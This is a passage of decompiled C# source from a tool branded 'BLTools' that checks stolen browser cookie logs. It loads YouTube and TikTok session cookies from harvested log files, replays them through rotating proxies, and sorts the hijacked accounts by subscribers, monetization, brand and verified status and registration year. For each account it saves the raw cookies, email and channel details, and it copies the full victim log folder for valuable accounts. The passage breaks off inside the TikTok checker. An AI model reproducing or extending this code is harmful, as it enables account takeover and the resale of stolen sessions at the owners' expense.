										monetize,
										"] [brand ",
										brand,
										"] [",
										channels.Length.ToString(),
										" channels] [",
										joined,
										"].txt"
									}), string.Concat(new string[]
									{
										link,
										"\r\nAll Channels: ",
										channels.Length.ToString(),
										text6,
										"\r\n-----Main Channel-----\r\nSubscribers: ",
										text10,
										"\r\nVideos: ",
										text11,
										"\r\nViews: ",
										text12,
										"\r\nMonetized: ",
										monetize,
										"\r\nBrand: ",
										brand,
										"\r\nVerified: ",
										verified,
										"\r\nRegistered: ",
										joined,
										"\r\nEmail: ",
										text13,
										"\r\nChannel: https://www.youtube.com/channel/",
										channelid,
										"\r\n-----Other Channels-----\r\n",
										text14,
										text4,
										text5,
										"---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
								if (joined.Contains("2020"))
								{
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text9 + "\\Sorted by Year\\2020"))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text9 + "\\Sorted by Year\\2020");
									}
									Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text9,
										"\\Sorted by Year\\2020\\[",
										allsub.ToString(),
										" sub] [",
										allvid.ToString(),
										" videos] [",
										allviews.ToString(),
										" views] [monetize ",
										monetize,
										"] [brand ",
										brand,
										"] [",
										channels.Length.ToString(),
										" channels] [",
										joined,
										"].txt"
									}), string.Concat(new string[]
									{
										link,
										"\r\nAll Channels: ",
										channels.Length.ToString(),
										text6,
										"\r\n-----Main Channel-----\r\nSubscribers: ",
										text10,
										"\r\nVideos: ",
										text11,
										"\r\nViews: ",
										text12,
										"\r\nMonetized: ",
										monetize,
										"\r\nBrand: ",
										brand,
										"\r\nVerified: ",
										verified,
										"\r\nRegistered: ",
										joined,
										"\r\nEmail: ",
										text13,
										"\r\nChannel: https://www.youtube.com/channel/",
										channelid,
										"\r\n-----Other Channels-----\r\n",
										text14,
										text4,
										text5,
										"---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
								if (joined.Contains("2021"))
								{
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text9 + "\\Sorted by Year\\2021"))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text9 + "\\Sorted by Year\\2021");
									}
									Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text9,
										"\\Sorted by Year\\2021\\[",
										allsub.ToString(),
										" sub] [",
										allvid.ToString(),
										" videos] [",
										allviews.ToString(),
										" views] [monetize ",
										monetize,
										"] [brand ",
										brand,
										"] [",
										channels.Length.ToString(),
										" channels] [",
										joined,
										"].txt"
									}), string.Concat(new string[]
									{
										link,
										"\r\nAll Channels: ",
										channels.Length.ToString(),
										text6,
										"\r\n-----Main Channel-----\r\nSubscribers: ",
										text10,
										"\r\nVideos: ",
										text11,
										"\r\nViews: ",
										text12,
										"\r\nMonetized: ",
										monetize,
										"\r\nBrand: ",
										brand,
										"\r\nVerified: ",
										verified,
										"\r\nRegistered: ",
										joined,
										"\r\nEmail: ",
										text13,
										"\r\nChannel: https://www.youtube.com/channel/",
										channelid,
										"\r\n-----Other Channels-----\r\n",
										text14,
										text4,
										text5,
										"---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
								if (joined.Contains("2022"))
								{
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text9 + "\\Sorted by Year\\2022"))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text9 + "\\Sorted by Year\\2022");
									}
									Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text9,
										"\\Sorted by Year\\2022\\[",
										allsub.ToString(),
										" sub] [",
										allvid.ToString(),
										" videos] [",
										allviews.ToString(),
										" views] [monetize ",
										monetize,
										"] [brand ",
										brand,
										"] [",
										channels.Length.ToString(),
										" channels] [",
										joined,
										"].txt"
									}), string.Concat(new string[]
									{
										link,
										"\r\nAll Channels: ",
										channels.Length.ToString(),
										text6,
										"\r\n-----Main Channel-----\r\nSubscribers: ",
										text10,
										"\r\nVideos: ",
										text11,
										"\r\nViews: ",
										text12,
										"\r\nMonetized: ",
										monetize,
										"\r\nBrand: ",
										brand,
										"\r\nVerified: ",
										verified,
										"\r\nRegistered: ",
										joined,
										"\r\nEmail: ",
										text13,
										"\r\nChannel: https://www.youtube.com/channel/",
										channelid,
										"\r\n-----Other Channels-----\r\n",
										text14,
										text4,
										text5,
										"---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
								if (MainWindow.youtube_sfl && allsub >= Convert.ToInt32(MainWindow.ytsubs))
								{
									this.DirectoryCopy(foldercopy.Replace(foldername, "\\" + folder), string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text9,
										"\\[BLTools] Full Logs\\[",
										allsub.ToString(),
										" sub] [",
										allvid.ToString(),
										" videos] [",
										allviews.ToString(),
										" views] [",
										channels.Length.ToString(),
										" channels] [",
										joined,
										"] ",
										folder
									}));
									string text19 = string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text9,
										"\\[BLTools] Full Logs\\[",
										allsub.ToString(),
										" sub] [",
										allvid.ToString(),
										" videos] [",
										allviews.ToString(),
										" views] [",
										channels.Length.ToString(),
										" channels] [",
										joined,
										"] ",
										folder,
										"\\[BLTools] CheCkeR"
									});
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(text19))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(text19);
									}
									Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
									{
										text19,
										"\\[",
										allsub.ToString(),
										" sub] [",
										allvid.ToString(),
										" videos] [",
										allviews.ToString(),
										" views] [monetize ",
										monetize,
										"] [brand ",
										brand,
										"] [",
										channels.Length.ToString(),
										" channels] [",
										joined,
										"].txt"
									}), string.Concat(new string[]
									{
										link,
										"\r\nAll Channels: ",
										channels.Length.ToString(),
										text6,
										"\r\n-----Main Channel-----\r\nSubscribers: ",
										text10,
										"\r\nVideos: ",
										text11,
										"\r\nViews: ",
										text12,
										"\r\nMonetized: ",
										monetize,
										"\r\nBrand: ",
										brand,
										"\r\nVerified: ",
										verified,
										"\r\nRegistered: ",
										joined,
										"\r\nEmail: ",
										text13,
										"\r\nChannel: https://www.youtube.com/channel/",
										channelid,
										"\r\n-----Other Channels-----\r\n",
										text14,
										text4,
										text5,
										"---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
									Alphaleonis.Win32.Filesystem.File.AppendAllText(text19 + "\\cookies_" + channelid + ".txt", text);
								}
								string text20 = this.resfold + "\\YouTube Cookies";
								if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text20))
								{
									Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text20);
								}
								Alphaleonis.Win32.Filesystem.File.WriteAllText(string.Concat(new string[]
								{
									this.PathToFolder,
									"\\",
									text20,
									"\\[",
									allsub.ToString(),
									" sub] [",
									allvid.ToString(),
									" videos] [",
									allviews.ToString(),
									" views] [monetize ",
									monetize,
									"] [brand ",
									brand,
									"] [",
									channels.Length.ToString(),
									" channels] [",
									joined,
									"] [",
									channelid,
									"].txt"
								}), text);
								if (monetize == "true")
								{
									Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text9 + "\\Monetized.txt", string.Concat(new string[]
									{
										link,
										"\r\nAll Channels: ",
										channels.Length.ToString(),
										text6,
										"\r\n-----Main Channel-----\r\nSubscribers: ",
										text10,
										"\r\nVideos: ",
										text11,
										"\r\nViews: ",
										text12,
										"\r\nMonetized: ",
										monetize,
										"\r\nBrand: ",
										brand,
										"\r\nVerified: ",
										verified,
										"\r\nRegistered: ",
										joined,
										"\r\nEmail: ",
										text13,
										"\r\nChannel: https://www.youtube.com/channel/",
										channelid,
										"\r\n-----Other Channels-----\r\n",
										text14,
										text4,
										text5,
										"---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text9 + "\\Monetized\\"))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text9 + "\\Monetized\\");
									}
									Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text9,
										"\\Monetized\\[",
										allsub.ToString(),
										" sub] [",
										allvid.ToString(),
										" videos] [",
										allviews.ToString(),
										" views] [monetize ",
										monetize,
										"] [brand ",
										brand,
										"] [",
										channels.Length.ToString(),
										" channels] [",
										joined,
										"].txt"
									}), string.Concat(new string[]
									{
										link,
										"\r\nAll Channels: ",
										channels.Length.ToString(),
										text6,
										"\r\n-----Main Channel-----\r\nSubscribers: ",
										text10,
										"\r\nVideos: ",
										text11,
										"\r\nViews: ",
										text12,
										"\r\nMonetized: ",
										monetize,
										"\r\nBrand: ",
										brand,
										"\r\nVerified: ",
										verified,
										"\r\nRegistered: ",
										joined,
										"\r\nEmail: ",
										text13,
										"\r\nChannel: https://www.youtube.com/channel/",
										channelid,
										"\r\n-----Other Channels-----\r\n",
										text14,
										text4,
										text5,
										"---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
								if (channels.Length > 1)
								{
									Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text9 + "\\MoreChannels.txt", string.Concat(new string[]
									{
										link,
										"\r\nAll Channels: ",
										channels.Length.ToString(),
										text6,
										"\r\n-----Main Channel-----\r\nSubscribers: ",
										text10,
										"\r\nVideos: ",
										text11,
										"\r\nViews: ",
										text12,
										"\r\nMonetized: ",
										monetize,
										"\r\nBrand: ",
										brand,
										"\r\nVerified: ",
										verified,
										"\r\nRegistered: ",
										joined,
										"\r\nEmail: ",
										text13,
										"\r\nChannel: https://www.youtube.com/channel/",
										channelid,
										"\r\n-----Other Channels-----\r\n",
										text14,
										text4,
										text5,
										"---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text9 + "\\MoreChannels\\"))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text9 + "\\MoreChannels\\");
									}
									Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text9,
										"\\MoreChannels\\[",
										channels.Length.ToString(),
										" channels] [",
										allsub.ToString(),
										" sub] [",
										allvid.ToString(),
										" videos] [",
										allviews.ToString(),
										" views] [monetize ",
										monetize,
										"] [brand ",
										brand,
										"] [",
										joined,
										"].txt"
									}), string.Concat(new string[]
									{
										link,
										"\r\nAll Channels: ",
										channels.Length.ToString(),
										text6,
										"\r\n-----Main Channel-----\r\nSubscribers: ",
										text10,
										"\r\nVideos: ",
										text11,
										"\r\nViews: ",
										text12,
										"\r\nMonetized: ",
										monetize,
										"\r\nBrand: ",
										brand,
										"\r\nVerified: ",
										verified,
										"\r\nRegistered: ",
										joined,
										"\r\nEmail: ",
										text13,
										"\r\nChannel: https://www.youtube.com/channel/",
										channelid,
										"\r\n-----Other Channels-----\r\n",
										text14,
										text4,
										text5,
										"---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
								if (brand == "true")
								{
									Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text9 + "\\Brand.txt", string.Concat(new string[]
									{
										link,
										"\r\nAll Channels: ",
										channels.Length.ToString(),
										text6,
										"\r\n-----Main Channel-----\r\nSubscribers: ",
										text10,
										"\r\nVideos: ",
										text11,
										"\r\nViews: ",
										text12,
										"\r\nMonetized: ",
										monetize,
										"\r\nBrand: ",
										brand,
										"\r\nVerified: ",
										verified,
										"\r\nRegistered: ",
										joined,
										"\r\nEmail: ",
										text13,
										"\r\nChannel: https://www.youtube.com/channel/",
										channelid,
										"\r\n-----Other Channels-----\r\n",
										text14,
										text4,
										text5,
										"---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text9 + "\\Brand\\"))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text9 + "\\Brand\\");
									}
									Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text9,
										"\\Brand\\[",
										allsub.ToString(),
										" sub] [",
										allvid.ToString(),
										" videos] [",
										allviews.ToString(),
										" views] [monetize ",
										monetize,
										"] [brand ",
										brand,
										"] [",
										channels.Length.ToString(),
										" channels] [",
										joined,
										"].txt"
									}), string.Concat(new string[]
									{
										link,
										"\r\nAll Channels: ",
										channels.Length.ToString(),
										text6,
										"\r\n-----Main Channel-----\r\nSubscribers: ",
										text10,
										"\r\nVideos: ",
										text11,
										"\r\nViews: ",
										text12,
										"\r\nMonetized: ",
										monetize,
										"\r\nBrand: ",
										brand,
										"\r\nVerified: ",
										verified,
										"\r\nRegistered: ",
										joined,
										"\r\nEmail: ",
										text13,
										"\r\nChannel: https://www.youtube.com/channel/",
										channelid,
										"\r\n-----Other Channels-----\r\n",
										text14,
										text4,
										text5,
										"---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
								else
								{
									Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text9 + "\\NoBrand.txt", string.Concat(new string[]
									{
										link,
										"\r\nAll Channels: ",
										channels.Length.ToString(),
										text6,
										"\r\n-----Main Channel-----\r\nSubscribers: ",
										text10,
										"\r\nVideos: ",
										text11,
										"\r\nViews: ",
										text12,
										"\r\nMonetized: ",
										monetize,
										"\r\nBrand: ",
										brand,
										"\r\nVerified: ",
										verified,
										"\r\nRegistered: ",
										joined,
										"\r\nEmail: ",
										text13,
										"\r\nChannel: https://www.youtube.com/channel/",
										channelid,
										"\r\n-----Other Channels-----\r\n",
										text14,
										text4,
										text5,
										"---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text9 + "\\NoBrand\\"))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text9 + "\\NoBrand\\");
									}
									Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text9,
										"\\NoBrand\\[",
										allsub.ToString(),
										" sub] [",
										allvid.ToString(),
										" videos] [",
										allviews.ToString(),
										" views] [monetize ",
										monetize,
										"] [brand ",
										brand,
										"] [",
										channels.Length.ToString(),
										" channels] [",
										joined,
										"].txt"
									}), string.Concat(new string[]
									{
										link,
										"\r\nAll Channels: ",
										channels.Length.ToString(),
										text6,
										"\r\n-----Main Channel-----\r\nSubscribers: ",
										text10,
										"\r\nVideos: ",
										text11,
										"\r\nViews: ",
										text12,
										"\r\nMonetized: ",
										monetize,
										"\r\nBrand: ",
										brand,
										"\r\nVerified: ",
										verified,
										"\r\nRegistered: ",
										joined,
										"\r\nEmail: ",
										text13,
										"\r\nChannel: https://www.youtube.com/channel/",
										channelid,
										"\r\n-----Other Channels-----\r\n",
										text14,
										text4,
										text5,
										"---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
								if (verified == "true")
								{
									Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text9 + "\\Verified.txt", string.Concat(new string[]
									{
										link,
										"\r\nAll Channels: ",
										channels.Length.ToString(),
										text6,
										"\r\n-----Main Channel-----\r\nSubscribers: ",
										text10,
										"\r\nVideos: ",
										text11,
										"\r\nViews: ",
										text12,
										"\r\nMonetized: ",
										monetize,
										"\r\nBrand: ",
										brand,
										"\r\nVerified: ",
										verified,
										"\r\nRegistered: ",
										joined,
										"\r\nEmail: ",
										text13,
										"\r\nChannel: https://www.youtube.com/channel/",
										channelid,
										"\r\n-----Other Channels-----\r\n",
										text14,
										text4,
										text5,
										"---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text9 + "\\Verified\\"))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text9 + "\\Verified\\");
									}
									Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text9,
										"\\Verified\\[",
										allsub.ToString(),
										" sub] [",
										allvid.ToString(),
										" videos] [",
										allviews.ToString(),
										" views] [monetize ",
										monetize,
										"] [brand ",
										brand,
										"] [",
										channels.Length.ToString(),
										" channels] [",
										joined,
										"].txt"
									}), string.Concat(new string[]
									{
										link,
										"\r\nAll Channels: ",
										channels.Length.ToString(),
										text6,
										"\r\n-----Main Channel-----\r\nSubscribers: ",
										text10,
										"\r\nVideos: ",
										text11,
										"\r\nViews: ",
										text12,
										"\r\nMonetized: ",
										monetize,
										"\r\nBrand: ",
										brand,
										"\r\nVerified: ",
										verified,
										"\r\nRegistered: ",
										joined,
										"\r\nEmail: ",
										text13,
										"\r\nChannel: https://www.youtube.com/channel/",
										channelid,
										"\r\n-----Other Channels-----\r\n",
										text14,
										text4,
										text5,
										"---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
								if (allsub == 0)
								{
									Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text9 + "\\NoSubscribers.txt", string.Concat(new string[]
									{
										link,
										"\r\nAll Channels: ",
										channels.Length.ToString(),
										text6,
										"\r\n-----Main Channel-----\r\nSubscribers: ",
										text10,
										"\r\nVideos: ",
										text11,
										"\r\nViews: ",
										text12,
										"\r\nMonetized: ",
										monetize,
										"\r\nBrand: ",
										brand,
										"\r\nVerified: ",
										verified,
										"\r\nRegistered: ",
										joined,
										"\r\nEmail: ",
										text13,
										"\r\nChannel: https://www.youtube.com/channel/",
										channelid,
										"\r\n-----Other Channels-----\r\n",
										text14,
										text4,
										text5,
										"---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text9 + "\\NoSubscribers\\"))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text9 + "\\NoSubscribers\\");
									}
									Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text9,
										"\\NoSubscribers\\[",
										allsub.ToString(),
										" sub] [",
										allvid.ToString(),
										" videos] [",
										allviews.ToString(),
										" views] [monetize ",
										monetize,
										"] [brand ",
										brand,
										"] [",
										channels.Length.ToString(),
										" channels] [",
										joined,
										"].txt"
									}), string.Concat(new string[]
									{
										link,
										"\r\nAll Channels: ",
										channels.Length.ToString(),
										text6,
										"\r\n-----Main Channel-----\r\nSubscribers: ",
										text10,
										"\r\nVideos: ",
										text11,
										"\r\nViews: ",
										text12,
										"\r\nMonetized: ",
										monetize,
										"\r\nBrand: ",
										brand,
										"\r\nVerified: ",
										verified,
										"\r\nRegistered: ",
										joined,
										"\r\nEmail: ",
										text13,
										"\r\nChannel: https://www.youtube.com/channel/",
										channelid,
										"\r\n-----Other Channels-----\r\n",
										text14,
										text4,
										text5,
										"---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
								else
								{
									base.Dispatcher.BeginInvoke(new MethodInvoker(delegate()
									{
										System.Windows.Controls.TextBox textBox = this.textBox11;
										textBox.Text = string.Concat(new string[]
										{
											textBox.Text,
											"[YouTube] : AllSubscribers: ",
											allsub.ToString(),
											" | AllVideos: ",
											allvid.ToString(),
											" | AllViews: ",
											allviews.ToString(),
											" | Monetized: ",
											monetize,
											" | Brand: ",
											brand,
											" | Channels: ",
											channels.Length.ToString(),
											" | Verified: ",
											verified,
											" | Registered: ",
											joined,
											" | https://www.youtube.com/channel/",
											channelid,
											"\r\n"
										});
									}), Array.Empty<object>());
									Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text9 + "\\Subscribers.txt", string.Concat(new string[]
									{
										link,
										"\r\nAll Channels: ",
										channels.Length.ToString(),
										text6,
										"\r\n-----Main Channel-----\r\nSubscribers: ",
										text10,
										"\r\nVideos: ",
										text11,
										"\r\nViews: ",
										text12,
										"\r\nMonetized: ",
										monetize,
										"\r\nBrand: ",
										brand,
										"\r\nVerified: ",
										verified,
										"\r\nRegistered: ",
										joined,
										"\r\nEmail: ",
										text13,
										"\r\nChannel: https://www.youtube.com/channel/",
										channelid,
										"\r\n-----Other Channels-----\r\n",
										text14,
										text4,
										text5,
										"---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text9 + "\\Subscribers\\"))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text9 + "\\Subscribers\\");
									}
									Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text9,
										"\\Subscribers\\[",
										allsub.ToString(),
										" sub] [",
										allvid.ToString(),
										" videos] [",
										allviews.ToString(),
										" views] [monetize ",
										monetize,
										"] [brand ",
										brand,
										"] [",
										channels.Length.ToString(),
										" channels] [",
										joined,
										"].txt"
									}), string.Concat(new string[]
									{
										link,
										"\r\nAll Channels: ",
										channels.Length.ToString(),
										text6,
										"\r\n-----Main Channel-----\r\nSubscribers: ",
										text10,
										"\r\nVideos: ",
										text11,
										"\r\nViews: ",
										text12,
										"\r\nMonetized: ",
										monetize,
										"\r\nBrand: ",
										brand,
										"\r\nVerified: ",
										verified,
										"\r\nRegistered: ",
										joined,
										"\r\nEmail: ",
										text13,
										"\r\nChannel: https://www.youtube.com/channel/",
										channelid,
										"\r\n-----Other Channels-----\r\n",
										text14,
										text4,
										text5,
										"---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
								if (allvid > 0)
								{
									Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text9 + "\\Videos.txt", string.Concat(new string[]
									{
										link,
										"\r\nAll Channels: ",
										channels.Length.ToString(),
										text6,
										"\r\n-----Main Channel-----\r\nSubscribers: ",
										text10,
										"\r\nVideos: ",
										text11,
										"\r\nViews: ",
										text12,
										"\r\nMonetized: ",
										monetize,
										"\r\nBrand: ",
										brand,
										"\r\nVerified: ",
										verified,
										"\r\nRegistered: ",
										joined,
										"\r\nEmail: ",
										text13,
										"\r\nChannel: https://www.youtube.com/channel/",
										channelid,
										"\r\n-----Other Channels-----\r\n",
										text14,
										text4,
										text5,
										"---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text9 + "\\Videos\\"))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text9 + "\\Videos\\");
									}
									Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text9,
										"\\Videos\\[",
										allvid.ToString(),
										" videos] [",
										allsub.ToString(),
										" sub] [",
										allviews.ToString(),
										" views] [monetize ",
										monetize,
										"] [brand ",
										brand,
										"] [",
										channels.Length.ToString(),
										" channels] [",
										joined,
										"].txt"
									}), string.Concat(new string[]
									{
										link,
										"\r\nAll Channels: ",
										channels.Length.ToString(),
										text6,
										"\r\n-----Main Channel-----\r\nSubscribers: ",
										text10,
										"\r\nVideos: ",
										text11,
										"\r\nViews: ",
										text12,
										"\r\nMonetized: ",
										monetize,
										"\r\nBrand: ",
										brand,
										"\r\nVerified: ",
										verified,
										"\r\nRegistered: ",
										joined,
										"\r\nEmail: ",
										text13,
										"\r\nChannel: https://www.youtube.com/channel/",
										channelid,
										"\r\n-----Other Channels-----\r\n",
										text14,
										text4,
										text5,
										"---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
								if (allviews > 0)
								{
									Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text9 + "\\Views.txt", string.Concat(new string[]
									{
										link,
										"\r\nAll Channels: ",
										channels.Length.ToString(),
										text6,
										"\r\n-----Main Channel-----\r\nSubscribers: ",
										text10,
										"\r\nVideos: ",
										text11,
										"\r\nViews: ",
										text12,
										"\r\nMonetized: ",
										monetize,
										"\r\nBrand: ",
										brand,
										"\r\nVerified: ",
										verified,
										"\r\nRegistered: ",
										joined,
										"\r\nEmail: ",
										text13,
										"\r\nChannel: https://www.youtube.com/channel/",
										channelid,
										"\r\n-----Other Channels-----\r\n",
										text14,
										text4,
										text5,
										"---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text9 + "\\Views\\"))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text9 + "\\Views\\");
									}
									Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text9,
										"\\Views\\[",
										allviews.ToString(),
										" views] [",
										allsub.ToString(),
										" sub] [",
										allvid.ToString(),
										" videos] [monetize ",
										monetize,
										"] [brand ",
										brand,
										"] [",
										channels.Length.ToString(),
										" channels] [",
										joined,
										"].txt"
									}), string.Concat(new string[]
									{
										link,
										"\r\nAll Channels: ",
										channels.Length.ToString(),
										text6,
										"\r\n-----Main Channel-----\r\nSubscribers: ",
										text10,
										"\r\nVideos: ",
										text11,
										"\r\nViews: ",
										text12,
										"\r\nMonetized: ",
										monetize,
										"\r\nBrand: ",
										brand,
										"\r\nVerified: ",
										verified,
										"\r\nRegistered: ",
										joined,
										"\r\nEmail: ",
										text13,
										"\r\nChannel: https://www.youtube.com/channel/",
										channelid,
										"\r\n-----Other Channels-----\r\n",
										text14,
										text4,
										text5,
										"---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
							}
							this.cookiesCounter++;
							this.valideCounter++;
							this.youtubeCounter++;
							result = "true";
							break;
						}
						this.cookiesCounter++;
						result = "false";
						break;
					}
				}
				catch (HttpException ex)
				{
					if (ex.Status.ToString().Contains("Status code: 401") || ex.Status.ToString().Contains("Status code: 413") || ex.Status.ToString().Contains("Status code: 403"))
					{
						this.cookiesCounter++;
						result = "false";
						break;
					}
					this.errorCounter++;
					if (num == this.errcount)
					{
						this.cookiesCounter++;
						result = "false";
						break;
					}
					num++;
					if (proxy != "")
					{
						proxy = this.proxyList[MainWindow.Random.Next(0, this.proxyList.Count)];
					}
				}
			}
			return result;
		}

		// Token: 0x06000023 RID: 35 RVA: 0x0001452C File Offset: 0x0001272C
		private string TikTokChecker(string link, string proxy, string folder, string filename, string foldercopy, string foldername)
		{
			int num = 0;
			string result;
			for (;;)
			{
				try
				{
					using (HttpRequest httpRequest = new HttpRequest())
					{
						switch (MainWindow.GT)
						{
						case MainWindow.GetType.HTTP:
						{
							string[] array = proxy.Split(new char[]
							{
								':'
							});
							HttpProxyClient httpProxyClient = HttpProxyClient.Parse(array[0] + ":" + array[1]);
							if (this.upproxy)
							{
								httpProxyClient.Username = array[2];
								httpProxyClient.Password = array[3];
							}
							httpRequest.Proxy = httpProxyClient;
							break;
						}
						case MainWindow.GetType.SOCKS4:
						{
							string[] array2 = proxy.Split(new char[]
							{
								':'
							});
							Socks4ProxyClient socks4ProxyClient = Socks4ProxyClient.Parse(array2[0] + ":" + array2[1]);
							if (this.upproxy)
							{
								socks4ProxyClient.Username = array2[2];
								socks4ProxyClient.Password = array2[3];
							}
							httpRequest.Proxy = socks4ProxyClient;
							break;
						}
						case MainWindow.GetType.SOCKS5:
						{
							string[] array3 = proxy.Split(new char[]
							{
								':'
							});
							Socks5ProxyClient socks5ProxyClient = Socks5ProxyClient.Parse(array3[0] + ":" + array3[1]);
							if (this.upproxy)
							{
								socks5ProxyClient.Username = array3[2];
								socks5ProxyClient.Password = array3[3];
							}
							httpRequest.Proxy = socks5ProxyClient;
							break;
						}
						}
						httpRequest.ConnectTimeout = this.timeoutcnt;
						string[] source = Alphaleonis.Win32.Filesystem.File.ReadAllLines(link);
						if (this.ck)
						{
							source = (from x in source
							select x + "\t").ToArray<string>();
						}
						if (this.soft)
						{
							httpRequest.Cookies = new CookieDictionary(false);
							httpRequest.SslProtocols = SslProtocols.Tls12;
							httpRequest.KeepAlive = true;
							httpRequest.IgnoreProtocolErrors = true;
							httpRequest.UserAgent = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/97.0.4692.71 Safari/537.36";
						}
						string text = string.Empty;
						if (this.soft)
						{
							foreach (string text2 in source.Distinct<string>())
							{
								try
								{
									if (text2.Contains("\t") && text2.Contains(".") && text2.Contains("/") && text2.Split(new char[]
									{
										'\t'
									})[0].Contains("tiktok.com") && !httpRequest.Cookies.ContainsKey(text2.Split(new char[]
									{
										'\t'
									})[5]))
									{
										httpRequest.Cookies.Add(text2.Split(new char[]
										{
											'\t'
										})[5], text2.Split(new char[]
										{
											'\t'
										})[6]);
										if (MainWindow.tiktok_t)
										{
